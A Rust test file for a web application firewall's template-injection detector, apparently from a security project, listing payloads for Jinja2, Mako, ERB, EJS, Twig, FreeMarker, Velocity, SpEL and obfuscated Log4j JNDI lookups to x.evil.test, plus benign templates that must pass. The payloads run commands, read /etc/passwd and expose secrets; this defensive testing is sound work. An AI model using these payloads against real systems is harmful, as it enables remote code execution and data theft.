//! Template injection. Every attack here ran in its engine (Jinja2, Mako, Tornado, ERB, EJS, Nunjucks, Twig,
//! FreeMarker, Velocity, SpEL) and gave a command, a file of the system or the secrets of the application.

use haldir_core::{WafConfig, WafFindingKind, WafRequestView, inspect_request};

fn is_found(text: &str) -> bool {
    let cfg = WafConfig {
        enabled: true,
        inspect_post_body_bytes: 1 << 20,
        // Many of these hold a shell command or SQL as well. Here the template has to be enough.
        syntactic_sqli: false,
        syntactic_shell: false,
        syntactic_xss: false,
        ..WafConfig::default()
    };
    let req = WafRequestView {
        method: "POST",
        path: "/search",
        query: None,
        headers: &[("Content-Type", "text/plain")],
        body: Some(text.as_bytes()),
        is_http10: false,
    };
    inspect_request(&cfg, &req).is_some_and(|f| f.kind == WafFindingKind::SyntacticSsti)
}

fn assert_found(attacks: &[&str]) {
    let missed: Vec<&&str> = attacks.iter().filter(|text| !is_found(text)).collect();
    assert!(missed.is_empty(), "{} not found: {missed:#?}", missed.len());
}

#[test]
fn python_templates() {
    assert_found(&[
        "{{lipsum['__glob'+'als__']['os']['popen']('id')['read']()}}", "{{ cycler['__in'+'it__']['__glob'+'als__']['os'] }}", "{{''['__cla''ss__']}}",
        "{{''|attr('__cla'~'ss__')}}", "{{''['\\x5f\\x5fclass\\x5f\\x5f']}}", "{%set a='__glob'%}{%set b='als__'%}{{lipsum[a~b].os.popen('id').read()}}",
        "${self.module.cache.util.os.popen('id').read()}", "${open('/etc/passwd').read()}", "<%import os%>${os.popen('id').read()}",
        "<%\nimport os\nx=os.popen('id').read()\n%>${x}", "{%raw open('/etc/passwd').read()%}", "{%import subprocess%}{{subprocess.check_output('id')}}",
        "{{self._TemplateReference__context}}", "{{config}}", "{{ config }}",
    ]);
}

#[test]
fn ruby_and_javascript_templates() {
    assert_found(&[
        "<%=%x(id)%>", "<%= %x[id] %>", "<%=exec 'id'%>", "<%= method('system').call('id') %>", "<%= public_send('system','id') %>", "<%=open('|id').read%>", "<%=File.open('/etc/passwd').read%>", "<%= IO.read('/etc/hosts') %>",
        "<%=Kernel.send('sys'+'tem','id')%>", "<%=send(:system,'id')%>", "<%=require 'open3';Open3.capture2('id')%>", "<%=ENV.to_a%>",
        "<%=process.mainModule.require('child_process').execSync('id')%>", "<%- global.process.mainModule.require('child_process') %>",
        "<%=process['mainMo'+'dule']['req'+'uire']('child_process')%>", "{{range.constructor('return process')()}}", "{{range['constr'+'uctor']('return 7*7')()}}",
        "{{[].constructor.constructor('return 7*7')()}}",
    ]);
}

#[test]
fn php_and_java_templates() {
    assert_found(&[
        "{{['id']|filter('system')}}", "{{ ['id']|map('passthru')|join }}", "{{['id','']|sort(\"system\")}}", "{{{'id':'shell_exec'}|map('call_user_func')|join}}",
        "{{['id']|filter('sys'~'tem')}}", "{{['id']|map(('system'))}}", "{{['id']|map(true?'system':'')}}", "{%set x=['system']%}{{['id']|map(x[0])|join}}", "{{['id']|filter('SYSTEM'|lower)}}", "{%for x in ['id']|filter('exec')%}{%endfor%}",
        "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}", "[#assign ex=\"freemarker.template.utility.Execute\"?new()]${ex(\"id\")}",
        "${(\"freemarker.templ\"+\"ate.utility.Exec\"+\"ute\")?new()(\"id\")}", "${\"\\x0066reemarker.template.utility.Execute\"?new()(\"id\")}",
        "#set($x='')$x.class.forName('java.lang.Runtime').getRuntime().exec('id')", "#set ($s='')#set($r=$s.getClass())$r",
        "${new java.util.Scanner(new java.io.File('/etc/passwd')).nextLine()}", "*{T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get('/etc/passwd'))}",
        "*{T(java.lang.Runtime).getRuntime().exec('id')}", "${T(System).getenv('PATH')}",
    ]);
}

#[test]
fn lookups_of_log4j() {
    assert_found(&[
        "${jndi:ldap://x.evil.test/a}", "admin${jndi:dns://x.evil.test}", "${jndi:${lower:l}${lower:d}a${lower:p}://x.evil.test/a}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://x.evil.test/a}", "${${env:NONE:-j}ndi:rmi://x.evil.test/a}", "${${lower:J}ndi:ldap://x.evil.test/a}",
        "${${upper:j}${upper:n}di:ldap://x.evil.test/a}", "${JNDI:LDAP://x.evil.test/a}", "${${lower:jndi}:${lower:rmi}://x.evil.test/a}", "${${env:X:-jndi}:ldap://x.evil.test/a}", "${${sys:x:-j}${date:n:-n}di:ldap://x.evil.test}",
    ]);
}

#[test]
fn a_probe_that_only_computes_is_found() {
    assert_found(&[
        "{{7*7}}", "{{7*'7'}}", "{{(7)*(7)}}", "{{7*7*7}}", "{{7**2}}", "{{'a'*9}}", "{{0x31*1}}", "{{7*7|int}}", "{{-7*7-}}", "{{7+7}}", "*{7*7}", "${{7*7}}",
        "{%print(7*7)%}", "{% print 7*7 %}", "{%set x=7*7%}{{x}}",
    ]);
}

#[test]
fn templates_and_code_that_people_write_are_text() {
    for text in [
        "Hello {{ user.name }}, your order {{order_id}} is ready", "{{ item.price * item.count }}", "{{ 1 + 1 }}", "{{config.title}}", "use {{config}} in the file",
        "{% for x in items %}{{ x|lower }}{% endfor %}", "{% if user.is_admin %}yes{% endif %}", "${data.constructor.name}(${data.length})", "${java.io.tmpdir}/x",
        "${java.version}", "${PORT:-8}", "${1:-y}", "${env:HOME}", "${env:LEVEL:-info}", "${lower:NAME}", "the jndi: prefix", "rg {{[--passthru|--passthrough]}}", "{{66+99|2^4|6 feet to cm|...}}", "#setup\nimport os\nos.system('aplay x.wav')", "# set the name\nx.__init__()",
        "<%= link_to 'Home', root_path %>", "<% if (a) { %>b<% } %>", "* { margin: 0 }", "*{color:red}", "${process.env.HOME}", "it''s {{ok}}", "a{{b}}'c'+'d'",
        "{{ 'it''s' }}", "+39 02 {{phone}}", "${theme === 'system' ? 'auto' : theme}", "{% if message['role'] == 'system' %}", "${roles.includes('system')}", "${messages.filter(m => m.role !== 'system')}", "${roles.map(r => r.name || 'system')}", "${process.env.TO_ADDRESS}", "{% set foo = 'foo' ~ 'bar' %}", "got #{@io.read(10).inspect}", "#{x ? \"bundle exec \" : \"\"}rbs", "${5 * 60 * 1000} (5 minutes)", "[#assignment] {{x}}",
    ] {
        assert!(!is_found(text), "{text:?}");
    }
}

#[test]
fn repeated_openings_take_linear_time() {
    for unit in ["*{", "#set(", "<#assign ", "{{'a'+'", "{{a''", "*{7*", "{%set x=", "{{7*7*", "${'a'~'b", "{{config", "${a:", "${lower:j", "${a:b:-c}"] {
        let flood = unit.repeat((1 << 18) / unit.len());
        let started = std::time::Instant::now();
        let _ = is_found(&flood);
        assert!(started.elapsed().as_secs() < 5, "{unit:?} took {:?}", started.elapsed());
    }
}
